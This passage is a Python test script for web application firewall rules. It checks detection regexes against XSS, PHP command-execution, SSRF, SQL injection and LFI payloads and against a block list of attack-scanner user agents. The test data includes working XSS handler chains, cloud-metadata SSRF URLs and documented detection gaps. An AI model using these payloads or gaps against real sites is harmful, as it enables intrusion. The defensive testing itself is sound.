    pin(re.compile(xss6_args, re.I), [
        ("javascript: alert(1)", True),
        ("javascript:  alert(1)", True),
        ("javascript:\nalert(1)", True),
        ("javascript:globalThis.alert(1)", True),
        ("javascript:String.fromCharCode(97)", True),
        ('javascript:atob("YWxlcnQoMSk=")()', True),
        ("javascript:this.foo()", True),
        ("javascript:(alert(1))", True),
        ("javascript:!alert(1)", True),
        ("javascript:alert`1`", True),
        ("javascript:window.location=url", True),
        ("data:text/html,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==", True),
        # Accepted cost of matching code shape: two sentences that quote code.
        ("how to javascript: fetch( data ) from a worker in 2024?", True),
        ("用 javascript: document.write( 会阻塞渲染，建议用 innerHTML", True),
        # Regression guards for the shape that must stay clear.
        ("javascript: the language of the web", False),
        ("javascript: location of the config file", False),
        ("javascript: self-service portal (SSO)", False),
        ("the javascript: scheme is deprecated in modern browsers", False),
    ], "vn_xss_0006/v19")

    # v19 handler-table growth. "<body onpageshow=alert(1)>" is a working
    # chain in every current browser and the table did not list it.
    pin(re.compile(args_pattern(by["vn_xss_0005"]), re.I), [
        ("<body onpageshow=alert(1)>", True),
        ("<div onhashchange=alert(1)>", True),
        ("<body onoffline=alert(1)>", True),
        ("<iframe onmessage=alert(1)>", True),
        ("<body onunload=alert(1)>", True),
        ("<div onstorage=alert(1)>", True),
        ("<div onpopstate=alert(1)>", True),
        ("<div onbeforeunload=alert(1)>", True),
        ("<body onafterprint=alert(1)>", True),
        ("<div onbeforeprint=alert(1)>", True),
        ("<body onlanguagechange=alert(1)>", True),
        ("<div onmessageerror=alert(1)>", True),
        ("<div onpointerrawupdate=alert(1)>", True),
        ("<div onpageswap=alert(1)>", True),
        ("<div onpagereveal=alert(1)>", True),
        ("<div onpagehide=alert(1)>", True),
        ("<body ononline=alert(1)>", True),
        ("<div onunhandledrejection=alert(1)>", True),
        ("<div onwebkitanimationend=alert(1)>", True),
        ("<div onwebkitanimationiteration=alert(1)>", True),
        ("<div onwebkitanimationstart=alert(1)>", True),
        ("<div onwebkittransitionend=alert(1)>", True),
        ("<div onanimationcancel=alert(1)>", True),
        ("turn on+off switch in the panel", False),
        ("讨论 onload 属性的用法", False),
        ("The onmouseover handler fires twice", False),
        ("iframe 的 onload 一直不触发", False),
        ("请问 onclick 事件怎么在 Vue 里绑定", False),
    ], "vn_xss_0005/v19")

    # vn_xss_0004 had NO behavioural pins before v19 — only a compile check.
    xss4_args = args_pattern(by["vn_xss_0004"])
    xss4_uri = uri_attack_pattern(by["vn_xss_0004"])
    pin(re.compile(xss4_args, re.I), [
        ("<script>alert(1)</script>", True),
        ("<script src=x>", True),
        ("<script/>", True),
        ("<script\n>", True),
        # No tag terminator, so not a tag.
        ("<scripture of the book", False),
        ("<scriptfoo", False),
        ("<script", False),
        ("<div class=container>", False),
        ("3 < 5 and 5 > 3", False),
        ("a <= b 比较表达式", False),
        # Accepted FP: a post that quotes the tag as an example.
        ("how to disable javascript <script> blocking in CSP?", True),
    ], "vn_xss_0004")
    check(xss4_uri == xss4_args,
          "vn_xss_0004 URI and Args branches share one value (v19)")
    if xss4_uri:
        pin(re.compile(xss4_uri, re.I), [
            ("/<script>alert(1)</script>", True),
            ("/static/js/app.js", False),
            ("/docs/script/overview.html", False),
        ], "vn_xss_0004/uri")

    # vn_rce_0008 also had no behavioural pins before v19.
    pin(re.compile(args_pattern(by["vn_rce_0008"]), re.I), [
        ("system($_GET['c'])", True),
        ("exec('ls')", True),
        ("shell_exec('ls')", True),
        ("passthru('ls')", True),
        ("proc_open('ls',[],$p)", True),
        ("create_function('$a','return $a;')", True),
        ("call_user_func([$o,'m'],$a)", True),
        ("popen('ls',$r)", True),
        # Word boundary: assert_options( and System.load() must stay clear.
        ("assert_options(ASSERT_ACTIVE,1)", False),
        ("System.load()", False),
        ("The execute() function is deprecated", False),
        ("python -c 'print(1)'", False),
        # Accepted miss, log tier: the \\b cannot sit before an underscore.
        ("pcntl_exec('/bin/sh')", False),
    ], "vn_rce_0008")

    # vn_rce_0009 likewise had none; v19 replaced the bare scheme with a
    # dotted-host requirement and added the jar:<scheme> shape.
    pin(re.compile(args_pattern(by["vn_rce_0009"]), re.I), [
        ("gopher://e.example/_", True),
        ("GOPHER://e.example/_", True),
        ("jar://e.example/x.jar", True),
        ("jar:http://e.example/x.jar!/", True),
        ("jar:ftp://e.example/x.jar!/", True),
        ("dict://1.2.3.4:11211/stats", True),
        # Prose and ops usage that the old bare "(?:gopher|dict|jar)://"
        # blocked, and that the dotted-host requirement now clears.
        ("dict://localhost:11211/stats for memcached debugging", False),
        ("python zipfile:// vs jar:// packaging", False),
        ("jar:// 不是标准 URL，见 Java URLClassLoader", False),
        ("gopher://localhost/_", False),
        ("RFC 1711 定义了 gopher 协议", False),
        ("https://jar-downloads.example.com/x.jar", False),
        ("a jar of pickles", False),
        ("the dict protocol on localhost", False),
        # Accepted miss: no host to validate.
        ("jar:file:///tmp/x.jar", False),
    ], "vn_rce_0009")

    pin(re.compile(args_pattern(by["vn_ssrf_0021"]), re.I), [
        ("http://169.254.169.254/latest/meta-data/", True),
        ("http://evil@169.254.169.254/", True),
        ("http://evil@10.0.0.1:8080/", True),
        ("http://user:pass@192.168.1.1/", True),
        ("http://evil@2130706433/", True),
        ("http://evil@0x7f000001/", True),
        ("http://user@example.com/", False),
        ("https://oauth.example.com/callback", False),
    ], "vn_ssrf_0021")

    # ---- 8b. vn_scanner_0014 scanner-UA pins (audit P2-29) ---------------
    # The busted rig's ngx.re stub is Lua-patterns-only (no (?i), no \b),
    # so this pattern's behaviour pins live here. Every vector was dual-run
    # against real PCRE (grep -P, same family nginx compiles ≈ with) before
    # landing: 31/31 agreed. The grep on this host links the same
    # libpcre2-8.so.0 nginx does, and the vectors are ASCII-only, so no
    # byte/CJK boundary divergence class (see header) applies and all
    # vectors pin here directly.
    sc = by["vn_scanner_0014"]
    check(sc["action"] == "block" and sc["enable"] is True
          and sc["category"] == "scanner" and sc["priority"] == 30,
          "vn_scanner_0014 block/enabled/scanner/@30")
    suap = re.compile(regex_values(sc["matcher"])[0], re.I)
    scanner_hits = [
        "ffuf/2.1.0", "FFuF/1.0.2",                     # tool UA + stylized case
        "fuzz faster u fool/3.0", "Fuzz Faster U Fool/4.0.0-beta",
        "myffuf",  # accepted: ffuf\b carries no LEFT boundary
        "Nikto/2.1.6", "Nmap Scripting Engine", "sqlmap/1.8.6",
        "WPScan v3.8.9", "wpscan-cli/1.0", "gobuster/3.8",
        "feroxbuster/1.3.0", "Nuclei - The Nuclei Project",
        "burpsuite-pro/1.0", "THC-Hydra 8.2", "Acunetix 19.2",
        "nessus-plugin-tester", "Mozilla/5.0 (compatible; OpenVAS)",
    ]
    for s in scanner_hits:
        check(suap.search(s), f"scanner hit: {s!r}")
    scanner_clears = [
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
        "Googlebot/2.1 (+http://www.google.com/bot.html)",
        "curl/8.5.0",  # curl/wget/requests are intentionally not in the list
        "wget/1.21.4", "python-requests/2.32.3", "Go-http-client/1.1",
        "jobuster/2.0",  # near-miss: gobuster\b never sits inside "jobuster"
        "Burp Scanner v1.7.36",  # documented gap: the branch is "burpsuite"
        # (no space), so spaced spellings of the tool walk past it
        "app-scan v1",  # hyphenated is not "appscan"
        "scanning the network for fun",
        "Mozilla/5.0 (compatible; Baiduspider)",
        "MyZapApp",  # zap\b: p->A is not a word boundary
    ]
    for s in scanner_clears:
        check(not suap.search(s), f"scanner clear: {s!r}")

    # ---- 7. other invariants (v14 sections retained) --------------------
    print("== v14 invariants retained ==")
    ex_vals = []
    for r in d["rules"]:
        for v in regex_values(r.get("matcher") or {}):
            if "phpmyadmin" in v.lower():
                ex_vals.append((r["id"], v))
    check(len(ex_vals) == 16 and all(v == NEW_EX for _, v in ex_vals),
          f"16 exemption sites carry the .php-tolerant pattern "
          f"(14 v14 rules + vn_rce_0025 + vn_sqli_0005; got {len(ex_vals)})")
    ex = re.compile(NEW_EX, re.I)
    for uri in ["/phpMyAdmin/", "/adminer.php", "/phpminiadmin.php", "/adminer.php/server"]:
        check(bool(ex.match(uri)), f"exempt: {uri}")
    for uri in ["/mysql/phpmyadmin/", "/tools/adminer.php", "/adminerEvil", "/adminer.phpx"]:
        check(not ex.match(uri), f"NOT exempt: {uri}")
    check(by["vn_spam_0019"]["action"] == "log"
          and by["vn_spam_0019"]["description"].startswith("Logs requests"),
          "vn_spam_0019 log + wording fixed")

    print("== regression spot checks ==")
    sqli1 = re.compile(args_pattern(by["vn_sqli_0001"]), re.I)
    check(bool(sqli1.search("id=1 union select password from users")), "vn_sqli_0001 union hits")
    check(not sqli1.search("the union of select members"), "vn_sqli_0001 english phrase clear")
    lfi11 = re.compile(args_pattern(by["vn_lfi_0011"]), re.I)
    check(bool(lfi11.search("php://input")), "vn_lfi_0011 php://input hits")
    check(not lfi11.search("file://intranet-link"), "vn_lfi_0011 v12 FP case clear")

    print()
    if FAILURES:
        print(f"FAILED: {len(FAILURES)} check(s)")
        for f_ in FAILURES:
            print("  -", f_)
        return 1
    print("ALL PASS")
    return 0


if __name__ == "__main__":
    sys.exit(main())
